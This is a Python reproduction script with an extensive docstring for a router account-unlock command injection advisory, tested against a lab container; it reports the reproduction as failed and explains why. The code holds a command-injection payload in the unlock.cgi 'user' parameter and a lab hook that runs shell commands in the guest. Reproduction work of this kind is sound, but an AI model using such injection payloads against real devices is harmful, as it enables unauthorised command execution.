#!/usr/bin/env python3
"""CVE-2026-142341 -- account unlock command injection.  NOT REPRODUCED.

CURRENT VERDICT: FAIL.  This file is kept because the negative result is
itself evidence, and because the parts that WERE established are useful.

WHAT THE ADVISORY SAYS
----------------------
"Attackers can save shell syntax in the username of an additional account and
then invoke the account unlock interface, which concatenates the username into a
command passed to system()."

WHAT WAS ESTABLISHED IN THIS ENVIRONMENT
----------------------------------------
- The unlock endpoint is `unlock.cgi?user=<value>`; admin-access.jsp:648 posts
  exactly that.
- httpd carries the format string `pam_tally2 -u %s -r` at .rodata 0x2592c.
- `/usr/sbin/pam_tally2` exists and works in the guest.
- Calling unlock.cgi DOES reach pam_tally2: after seeding failure records for
  adm, `unlock.cgi?user=adm` reset adm's counter (16 -> 1) while the counter for
  nobody, untouched, stayed put.

WHAT BLOCKS IT
--------------
The value does not pass through a shell.  Measured:

  - `;`, `|`, `&`, `$( )` and backticks in `user` all fail to execute.
  - `user="nobody x"` does NOT reset nobody, and produces no
    "Unrecognised option x" error.  A shell would split that into separate
    argv entries and pam_tally2 would complain; a single argv entry makes
    pam_tally2 sit waiting on stdin instead.  The observed behaviour matches the
    single-argv (execv-style) case.
  - unlock.cgi answers in 0.0s for every payload, so it is not waiting on a
    child process either.

So in V3.5.118 the `pam_tally2 -u %s -r` string does not appear to be used as a
system() command line, or the value is sanitised before it gets there.  Either
way the injection the advisory describes was not achieved here.

WHY THE FORMAT STRING LOOKS UNREACHABLE
---------------------------------------
A whole-binary search for an absolute pointer to 0x42592c (the string's vaddr)
finds none, and capstone finds no lui/addiu pair building that address.  The
same search on a string that is definitely used (`login.jsp`) also finds
nothing, which says httpd addresses strings through the GOT rather than inline
constants -- so the negative result is about the tooling, not proof the string
is dead code.  It is recorded as unresolved, not as "unused".

WHAT THIS SCRIPT DOES
---------------------
Runs the attack and reports the truth.  It does not fake a PASS: the verdict is
PASS only if the injected command's marker is found, and it is not.

USAGE
-----
    python3 poc/cve_2026_142341.py [port]
"""
import os
import subprocess
import sys
import time
import urllib.parse

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "tools"))
import httpc

PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 18092
CONTAINER = "inrouter3xx"
MARKER = "/tmp/CVE_2026_142341_PROOF"
KEEP = "adm_users=adm%2C123456%2C0"


def log():
    return subprocess.run(["docker", "logs", CONTAINER],
                          capture_output=True, text=True).stdout


def login(tries=6):
    for _ in range(tries):
        c = httpc.login(PORT)
        if c:
            return c
        time.sleep(3)
    return ""


def guest(cookie, cmd, timeout=60):
    """Only console lines produced after this request are returned: docker logs
    accumulates across the whole boot, so a plain grep hands back the previous
    command's output as if it were this one's."""
    before = len(log())
    httpc.request(PORT, "/apply.cgi", cookie=cookie,
                  body="dls_url=" + urllib.parse.quote("LAB_MARK " + cmd, safe='')
                       + "&" + KEEP, timeout=40)
    end = time.time() + timeout
    while time.time() < end:
        time.sleep(4)
        new = log()[before:]
        if "LABSHELL: rc=" in new:
            return "\n".join(
                l[len("LABOUT| "):] for l in new.splitlines()
                if l.startswith("LABOUT| "))
    return ""


def main():
    cookie = login()
    if not cookie:
        print("REPRO_VERDICT: FAIL no authenticated web session")
        return 1
    print("[1] authenticated as adm")

    guest(cookie, "rm -f " + MARKER)

    # Confirm the endpoint reaches pam_tally2 at all, by its side effect.  This
    # is what makes the FAIL informative: the call happens, the injection does
    # not.
    for _ in range(3):
        httpc.login(PORT, user="adm", password="definitelywrong")
    before = guest(cookie, "/usr/sbin/pam_tally2 -u adm")
    raw = httpc.request(PORT, "/unlock.cgi?user=adm", cookie=cookie, timeout=30)
    time.sleep(2)
    after = guest(cookie, "/usr/sbin/pam_tally2 -u adm")
    reached = before.strip() != after.strip()
    print("[2] unlock.cgi reached pam_tally2 (counter changed):", reached)
    print("    before:", before.strip().splitlines()[-1:] or ["-"])
    print("    after :", after.strip().splitlines()[-1:] or ["-"])

    # The attack.
    inj = "$(touch %s)" % MARKER
    t0 = time.time()
    raw = httpc.request(PORT, "/unlock.cgi?user=" + urllib.parse.quote(inj, safe=''),
                        cookie=cookie, timeout=30)
    print("[3] unlock.cgi with %r -> %s in %.1fs"
          % (inj, httpc.split(raw)[0], time.time() - t0))

    for _ in range(3):
        time.sleep(2)
    chk = guest(cookie, "ls -l " + MARKER)
    print("[4] marker:", chk.strip() or "(absent)")

    if MARKER in chk and "No such file" not in chk:
        print("REPRO_VERDICT: PASS the injected command ran -- %s exists" % MARKER)
        return 0
    print("REPRO_VERDICT: FAIL the username reached pam_tally2 but was not "
          "interpreted by a shell; no command executed")
    return 1


if __name__ == "__main__":
    sys.exit(main())
